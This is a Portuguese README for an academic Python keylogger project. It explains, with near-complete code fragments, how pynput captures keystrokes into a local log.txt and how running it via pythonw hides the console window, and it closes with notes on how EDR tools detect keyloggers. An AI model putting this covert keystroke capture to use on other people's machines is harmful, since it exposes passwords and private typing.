# keilogger
projeto academico
# Keylogger Educacional em Python

> **Aviso Acadêmico / Ético:** Este projeto foi desenvolvido exclusivamente para fins **educacionais e acadêmicos**, com o objetivo de demonstrar na prática como funciona a captura de eventos de teclado em sistemas operacionais e reforçar a importância da segurança da informação e da detecção de ameaças (como malwares do tipo *keylogger*). Não utilize este código em dispositivos de terceiros ou sem autorização explícita.

---

## Sobre o Projeto

Este repositório contém um script simples em Python (`keylogger.pyw`) que utiliza a biblioteca `pynput` para monitorar e registrar teclas pressionadas em um arquivo de texto local (`log.txt`).

O uso da extensão `.pyw` (específica para Windows) permite que o script seja executado pelo `pythonw.exe` em segundo plano, sem abrir uma janela de terminal/console visível durante a execução.

---

## Estrutura do Projeto

```text
KEYLOGGER/
├── .gitignore         # Arquivos e pastas ignorados pelo Git (.venv, logs, cache)
├── keylogger.pyw      # Script principal de captura de teclas
├── requirements.txt   # Dependências do projeto (pynput)
├── README.md          # Documentação do projeto
└── log.txt            # Arquivo de saída gerado automaticamente ao executar o script
```

---

## Tecnologias Utilizadas

- **Python 3**
- **[pynput](https://pypi.org/project/pynput/)**: Biblioteca Python utilizada para controlar e monitorar dispositivos de entrada (teclado e mouse).

---

## Explicação Detalhada do Código (`keylogger.pyw`)

### 1. Importação da biblioteca
```python
from pynput import keyboard
```
Importa o módulo `keyboard` da biblioteca `pynput`, responsável por escutar (*listen*) os eventos do teclado no sistema operacional.

---

### 2. Conjunto de teclas ignoradas (`IGNORAR`)
```python
IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}
```
Define um conjunto (`set`) com teclas modificadoras e de controle (como `Shift`, `Ctrl`, `Alt`, `Caps Lock` e `Windows/Cmd`) que não precisam ser registradas individualmente no arquivo de log, evitando poluição visual no `log.txt`.

---

### 3. Função de callback `on_press(key)`
A função `on_press(key)` é executada automaticamente toda vez que uma tecla é pressionada:

1. **Teclas alfanuméricas e símbolos (`try`)**:
   ```python
   try:
       with open("log.txt", "a", encoding="utf-8") as f:
           f.write(key.char)
   ```
   - Teclas comuns (letras, números e símbolos) possuem o atributo `.char`.
   - O arquivo `log.txt` é aberto no modo append (`"a"`) com codificação `utf-8`, acrescentando o caractere digitado ao final do arquivo sem sobrescrever o conteúdo anterior.

2. **Teclas especiais (`except AttributeError`)**:
   Quando o usuário pressiona uma tecla especial (como `Enter`, `Space`, `Tab`, `Esc`, etc.), o objeto `key` não possui o atributo `.char`, disparando uma exceção `AttributeError`. O bloco `except` trata esses casos de forma legível:
   - `keyboard.Key.space` → grava um espaço (`" "`)
   - `keyboard.Key.enter` → grava uma quebra de linha (`"\n"`)
   - `keyboard.Key.tab` → grava uma tabulação (`"\t"`)
   - `keyboard.Key.alt_gr` → grava um espaço (`" "`)
   - `keyboard.Key.esc` → grava o marcador `"[ESC]"`
   - Teclas presentes em `IGNORAR` → são ignoradas (`pass`)
   - Demais teclas especiais → são registradas no formato `[nome_da_tecla]` (ex.: `[Key.backspace]`)

---

### 4. Inicialização do Listener
```python
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```
- `keyboard.Listener(on_press=on_press)` cria e inicia o ouvinte de eventos de teclado em uma *thread* dedicada, associando a função `on_press` ao evento de pressionamento de tecla.
- `listener.join()` mantém o programa em execução contínua aguardando novos eventos do teclado até que o processo seja encerrado.

---

## Como Executar (em Ambiente de Testes Controlado)

1. **Clone o repositório e acesse a pasta do projeto:**
   ```bash
   git clone <URL-DO-REPOSITORIO>
   cd KEYLOGGER
   ```

2. **Crie e ative um ambiente virtual (opcional, recomendado):**
   ```bash
   python -m venv .venv
   # No Windows (PowerShell):
   .venv\Scripts\Activate.ps1
   ```

3. **Instale as dependências necessárias:**
   ```bash
   pip install -r requirements.txt
   ```

4. **Execute o script:**
   ```bash
   python keylogger.pyw
   ```
   *(Para executar em segundo plano no Windows sem janela de terminal, utilize `pythonw keylogger.pyw`.)*

5. **Visualize os registros:**
   As teclas digitadas durante o teste serão gravadas no arquivo `log.txt` criado no mesmo diretório. Para encerrar a execução, interrompa o processo no terminal (`Ctrl + C`) ou pelo Gerenciador de Tarefas (caso tenha iniciado com `pythonw`).

---

## Conceitos Defensivos: Como Sistemas Detectam *Keyloggers*

Para fins de estudo em segurança defensiva, vale observar os principais mecanismos que sistemas operacionais e soluções de proteção (EDR/Antivírus) utilizam para detectar e mitigar esse tipo de técnica:

- **Monitoramento de *Hooks* de Entrada:** No Windows, bibliotecas como `pynput` registram ganchos globais de teclado via APIs como `SetWindowsHookEx` (`WH_KEYBOARD_LL`). Soluções de segurança auditam processos não assinados ou incomuns que instalam *hooks* globais de entrada.
- **Execução Oculta (`pythonw.exe`):** Processos sem janela de console ou rodando a partir de diretórios de usuário suspeitos chamam atenção em análises comportamentais.
- **Escrita Contínua em Disco:** Abertura frequente de arquivos de texto para gravação incremental (`log.txt`) pode gerar padrões detectáveis por heurísticas de comportamento.
- **Controle de Privilégios e Integridade:** Manter permissões restritas (princípio do menor privilégio), assinatura de código e políticas de execução de scripts reduz a superfície de ataque.

---

## Boas Práticas ao Subir no GitHub

O arquivo `.gitignore` já está configurado para evitar o envio acidental de arquivos desnecessários ou sensíveis ao repositório remoto, como:
- A pasta do ambiente virtual (`.venv/`)
- Arquivos de log gerados nos testes (`log.txt`)
- Cache do Python (`__pycache__/`)
